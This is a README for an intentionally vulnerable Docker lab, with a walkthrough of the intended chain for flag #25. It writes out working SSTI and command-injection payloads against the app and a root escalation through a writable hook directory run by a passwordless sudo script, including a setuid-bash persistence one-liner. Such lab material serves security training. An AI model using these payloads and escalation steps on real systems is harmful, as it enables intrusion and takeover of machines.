# NULL//VOID in Docker — with a privilege-escalation stage

Running the lab in a container gives you a full attack chain that a plain website cannot:

```
web vulnerability  ->  code execution as a low-priv user  ->  escalate to root  ->  root flag
```

Your Windows machine stays out of reach — the container is the blast radius. This matters,
because in hard mode the app has **real remote code execution** (command injection in the ping
tool, and SSTI in the template preview). Never run those against your host unprotected, and
never expose this container to a network.

## Build and run

```powershell
docker compose up --build
```

Then open http://127.0.0.1:8080 (it starts in hard mode). Stop with `Ctrl+C`, or
`docker compose down`.

The host side is pinned to `127.0.0.1`, so the vulnerable app is not reachable from your LAN.
Leave it that way.

## The intended privilege-escalation chain (flag #25)

1. **Get a shell as `nvapp` (the web user).** Use any RCE in the app, for example:
   - **SSTI** at `/preview`:
     `<%= global.process.mainModule.require('child_process').execSync('id').toString() %>`
   - or **command injection** at the ping tool `/tools`: host = `127.0.0.1; id`
   Either one runs commands inside the container as `nvapp`.

2. **Look around.** `sudo -l` shows that `nvapp` may run `/usr/local/bin/backup.sh` as root
   with no password:
   ```
   (root) NOPASSWD: /usr/local/bin/backup.sh
   ```

3. **Spot the misconfiguration.** The script itself is **not** writable (`ls -l /usr/local/bin/backup.sh`
   shows `-rwxr-xr-x`, root-owned). But read it — it **sources every `*.sh` hook** in `/opt/nv/hooks/`,
   and that directory is owned by `nvapp` and group-writable (`ls -ld /opt/nv/hooks` shows `drwxrwxr-x nvapp`).
   So you cannot rewrite the root script, but you *can* drop a file it will happily run as root.

4. **Escalate.** Plant a payload hook, then trigger the root-run script:
   ```sh
   echo 'cat /root/shard25.txt' > /opt/nv/hooks/pwn.sh
   sudo /usr/local/bin/backup.sh
   ```
   (Or drop a persistent root shell: `echo 'cp /bin/bash /tmp/rootbash && chmod +s /tmp/rootbash' > /opt/nv/hooks/pwn.sh; sudo /usr/local/bin/backup.sh; /tmp/rootbash -p`.)

5. **Read the root-only shard** at `/root/shard25.txt`, then finish the NIGHTMARE chain for #25
   like any other: proof-of-work, `POST /vault {id:25, shard, proof}`, decode the sealed flag, and
   submit it on the scoreboard. (On this hardened lab the root file holds the *shard*, not the flag
   itself — being root only gets you the shard; the vault still makes you earn the rest.)

## How to do step 1 through the browser alone (no shell tooling)

The SSTI preview will run `execSync` for you and print the output on the page, so you can walk
the whole chain from the `/preview` box:

```
<%= global.process.mainModule.require('child_process').execSync('sudo -l').toString() %>
<%= global.process.mainModule.require('child_process').execSync('cat /usr/local/bin/backup.sh; ls -ld /opt/nv/hooks').toString() %>
<%= global.process.mainModule.require('child_process').execSync("echo 'cat /root/shard25.txt' > /opt/nv/hooks/pwn.sh && sudo /usr/local/bin/backup.sh").toString() %>
```

## Reset

Each `docker compose up --build` starts from a fresh database (the `data/` folder is not copied
into the image). To wipe everything including the image layer: `docker compose down --rmi local`.

## Note on Node + SQLite

`db.js` uses the built-in `node:sqlite`. The image is `node:24-slim`, where it is unflagged
(matching the host). If you rebase onto Node 22, start it with `node --experimental-sqlite server.js`.
